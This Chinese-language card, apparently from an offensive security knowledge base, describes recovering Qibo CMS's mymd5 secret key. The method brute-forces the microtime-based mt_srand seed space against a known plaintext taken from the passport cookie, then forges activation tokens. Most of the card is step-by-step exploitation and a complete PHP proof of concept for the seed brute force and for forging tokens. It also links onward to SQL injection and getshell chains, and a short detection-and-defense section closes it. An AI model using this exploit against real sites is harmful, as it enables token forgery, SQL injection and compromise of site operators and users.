---
id: crypto-prng-qibo-cms-mymd5-microtime-seed-brute-passport-cookie-key-recovery
title: 齐博CMS mymd5 密钥恢复与激活序列伪造：mt_srand((double)microtime()*1000000) 六位种子 + passport cookie 已知明文爆破出 $webdb[mymd5]
type: scenario
domain: crypto
path: crypto/prng
technique: qibo-cms-mymd5-microtime-seed-bruteforce-passport-cookie-key-recovery
tags:
- prng
- php
- mt19937
- seed-bruteforce
- mt-srand
- known-plaintext
- key-recovery
- qibo
- cms
- microtime
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1420
  verified_at: '2026-12-20T11:27:16+08:00'
  notes: 已对照原文与全部19张图核对：mymd5/rands/synlogin 代码、种子枚举脚本、829598 命中与 passport cookie 结构一致；未在真实环境复现爆破；已删除原文未给出的版本猜测
url: /docs/crypto/prng/crypto-prng-qibo-cms-mymd5-microtime-seed-brute-passport-cookie-key-recovery/
draft: false
kb_aliases:
- 齐博CMS mymd5 密钥
- $webdb[mymd5]
- rands() 种子爆破
- passport cookie 已知明文
- md5_id 伪造
- 激活序列伪造
- mymd5 密钥恢复
---

## 一句话结论

齐博CMS 的自定义加解密 `mymd5()` 用 `$secret_string = $webdb[mymd5].$rand.'5*j,.^&;?.%#@!'` 派生 XOR 流密钥（再与 10 位 md5 校验码混合），而 `$webdb[mymd5]` 是 `rands(10)` 以 `mt_srand((double)microtime()*1000000)` 播种生成的 10 位小写字母数字串——种子只有 0~999999 共 100 万种。攻击者注册并登录一个已知口令的账号，从登录下发的 `passport` cookie 里拿到 `mymd5(md5(口令))` 这一组已知明文/密文，在本地遍历 0~999999 个种子复算 mymd5 直到命中，即可恢复 `$webdb[mymd5]`；随后本地调用站点 mymd5() 算法加密任意明文，伪造出合法的激活序列 `md5_id`（以及其他任何受 mymd5 保护的 token）。

## 原理

- **mymd5 算法（EN 加密）**：
  1. `$md5code = substr(md5($string), 8, 10)`（10 位校验码）；
  2. `$key = md5($md5code . $webdb[mymd5] . $rand . '5*j,.^&;?.%#@!')`（默认 `$rand=''`，盐为固定字符串）；
  3. 明文字节逐位与 `$key[$i % 32]` 异或；
  4. 输出 `base64_encode(密文) . $md5code`，`+` 替换为 `QIBO|ADD`（DE 时先换回）。
  DE 解密时取末尾 10 位为 `$md5code`，base64 解码后异或，再校验 `substr(md5($code),8,10) == $md5code`。所以只要知道 `$webdb[mymd5]`，就能对任意明文（含带引号的 SQL 注入载荷）本地加密并伪造合法密文。
- **密钥从哪来**：`do/.activate.php` 首次使用时若 `!$webdb[mymd5]` 就执行 `$webdb[mymd5]=rands(10);`，并 `REPLACE INTO {$pre}config` 与 `write_file(ROOT_PATH."data/config.php", ...)` 持久化。`rands()` 是 `mt_srand((double)microtime() * 1000000)` 后用 `mt_rand(0, 61)` 从 `ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789abcdefghijklmnopqrstuvwxyz` 取 10 个字符并 `strtolower()`——`(double)microtime()*1000000` 只有 0~999999 六位，种子空间 10^6，且未使用密码学随机源。
- **已知明文从哪来**：
  - 激活链接 `do/activate.php?job=activate&md5_id=$md5_id` 中 `$md5_id = str_replace('+','%2B', mymd5("{$rs[username]}\t{$rs[password]}"))`，明文是 `用户名\t密码(md5 值)`，会随注册激活邮件外发；
  - 登录成功时 `synlogin()` 执行 `set_cookie("passport","$rs[uid]\t$username\t".mymd5("$rs[password]",'EN'),86400)`，cookie 第三段就是 `mymd5(md5(明文口令))`（前两段是 uid 与用户名）。攻击者用自己注册的账号即可同时掌握明文（md5(口令)）与密文。
- **为什么能做本地爆破**：mt_rand 是确定性 PRNG，同一种子、同一调用序列输出完全一致；`rands()` 每次调用先 `mt_srand` 重播种，所以只要枚举 10^6 个种子、每个种子复算一次 `mymd5(md5(口令))` 并与 cookie 密文比较，命中种子对应的 10 位串就是 `$webdb[mymd5]`。原文在 100 万次内命中（种子 829598，恢复出 10 位密钥）。
- **另一条路**：直接对远程 activate.php 逐个种子发请求（构造 `md5_id = mymd5(候选密钥下的某明文)` 看响应差异），最多 100 万次请求；或对注册激活邮件里的 md5_id 做同样的本地爆破（不必登录）。

## 触发条件

- 目标为使用 `mymd5()` 的齐博CMS（原文未标注具体版本），允许自助注册、激活流程通过 `do/activate.php` 完成。
- 登录后会下发 `passport` cookie（`synlogin()` 生效），cookie 中可见 `mymd5(md5(口令))`。
- `$webdb[mymd5]` 仍为空时由 `rands(10)` 生成、未被站长手工改成强随机密钥（原文提醒“站长不修改默认密钥”）。
- 攻击者本地能运行 PHP 复现 `mt_rand(0,61)` 序列（需与目标 PHP 版本的 mt_rand 实现一致）并完成约 10^6 次 mymd5 计算。
- 若走本地爆破路线，需要成功登录一个已知口令的自注册账号。

## 利用步骤

1. 在目标注册一个已知口令的普通用户（原文用 admin123/admin123）并登录；建议同时记录注册激活邮件链接里的 md5_id 作为第二组样本。
2. 取登录响应的 `Set-Cookie` 或浏览器 cookie 中的 `passport` 值，已知其结构为 `uid\tusername\tmymd5(md5(口令))`。URL 解码后取第三段（`base64...=<10位校验码>`）作为密文。
3. 在本地按站点源码准备 `rands_seeded($seed)`（`mt_srand($seed)` 后取 10 位并 strtolower）与 `mymd5_local($string, $action, $rand, $webdb_mymd5)`。
4. 从 `seed=999999` 递减到 `0`：计算候选密钥 `$k = rands_seeded($seed)`，再算 `mymd5_local(md5($passwd), 'EN', '', $k)`；与 cookie 第三段完全相等即命中，`$k` 就是 `$webdb[mymd5]`。
5. 用恢复出的 `$k` 在本地任意加密：`mymd5_local($payload, 'EN', '', $k)`，得到合法 md5_id 或其它 mymd5 token；注意 URL 传递时 `+` 要写成 `%2B`（站内用 `QIBO|ADD` 占位）。
6. 把伪造的 md5_id 交给 `do/activate.php?job=activate&md5_id=...`（后续可触发 SQL 注入，见关联卡）。

## PoC

原文核心爆破脚本（略去无关输出）：

```php
<?php
$md5_id = "VlUJBwQHVQcOVVVRDwNWAlMCCFMAAwZYXFUEAVYGA1U=1f1f2c0a1c"; // passport cookie 第三段
$passwd = "admin123";                                              // 自己注册的已知口令
for ($seed = 999999; $seed >= 0; $seed--) {
    $webdb_mymd5 = rands_seeded($seed);
    if (mymd5_local(md5($passwd), 'EN', '', $webdb_mymd5) === $md5_id) {
        echo "seed=$seed key=$webdb_mymd5\n";   // 原文在种子 829598 处命中，得到 10 位密钥
        break;
    }
}
```

```php
// 与站点 rands()/mymd5() 等价的本地实现（mymd5 的密钥改为参数传入）
function rands_seeded($seed, $length = 10) {
    $chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789abcdefghijklmnopqrstuvwxyz';
    mt_srand($seed);
    $hash = '';
    for ($i = 0; $i < $length; $i++) $hash .= $chars[mt_rand(0, strlen($chars) - 1)];
    return strtolower($hash);
}

function mymd5_local($string, $action = 'EN', $rand = '', $webdb_mymd5 = '') {
    if ($action == 'DE') $string = str_replace('QIBO|ADD', '+', $string);
    $secret_string = $webdb_mymd5 . $rand . '5*j,.^&;?.%#@!';
    if ($string === '') return '';
    if ($action == 'EN') $md5code = substr(md5($string), 8, 10);
    else { $md5code = substr($string, -10); $string = substr($string, 0, strlen($string) - 10); }
    $key = md5($md5code . $secret_string);
    $string = ($action == 'EN' ? $string : base64_decode($string));
    $code = '';
    for ($i = 0; $i < strlen($string); $i++) $code .= $string[$i] ^ $key[$i % 32];
    if ($action == 'DE') return substr(md5($code), 8, 10) == $md5code ? $code : null;
    $code = base64_encode($code) . $md5code;
    return str_replace('+', 'QIBO|ADD', $code);
}
```

## 变体与关联

- 变体：不改密钥、直接对远程 activate.php 逐种子爆破（10^6 次请求，看页面回显/报错是否出现注入特征）。
- 变体：对注册时收到的激活邮件链接 md5_id 做本地爆破，无需登录（明文为 `用户名\tmd5(口令)`）。
- 变体：`$webdb[mymd5]` 也写入 `data/config.php`，任意文件读取/备份泄露同样可直接拿到密钥。
- 关联：[[web-generic-sqli-qibo-cms-activate-md5-id-mymd5-username-updatexml]]（用伪造 md5_id 触发 do/activate.php 的 username SQL 注入）、[[web-php-rce-qibo-cms-admin-guide-fid-column-name-assert-interpolation]]（同文后续：后台栏目名写 guide_fid.php getshell）、[[crypto-prng-dzzoffice-authkey-mt-seed-recovery-file-write-rce]]（另一 CMS 的 mt_rand 种子恢复 + 已知明文校验）、[[crypto-prng-php-mt-rand-small-seed-upload-filename-bruteforce]]（小种子空间枚举）、[[crypto-prng-rand-output-space-enum-derived-secret-known-plaintext]]（已知明文枚举派生密钥）、[[crypto-prng-php-mt-srand-time-prefix-seed-prediction]]（时间种子预测）。
- 边界：站长若更换 `$webdb[mymd5]` 或改了 mymd5 实现（换盐/换加密）则失效；PHP 7.1 起 `mt_rand()` 的区间取模实现与旧版不同（PHP 7.1+ 可用 `mt_srand($seed, MT_RAND_PHP)` 兼容旧序列），本地复算必须与目标 PHP 版本一致；种子来自首次生成时刻的微秒，0~999999 全覆盖才有保证。

## 检测与防御

- 检测：同一 IP 大量注册/登录；`do/activate.php` 收到异常长或带 base64 特征的 `md5_id`；响应出现 `XPATH syntax error`/`数据库连接出错` 等注入报错；`data/config.php`、`data/guide_fid.php` 被异常读取或修改。
- 防御：不要用 `microtime()` 微秒数做密钥种子，改用 `random_bytes()`/`openssl_random_pseudo_bytes()` 生成随机密钥；自定义 XOR+md5 的 mymd5 不能作为安全边界，token 应使用服务端存储的一次性随机串并绑定用户与有效期；不要把 `mymd5(口令)` 放进 cookie 或邮件外发；`display_errors` 关闭，SQL 查询全部参数化。
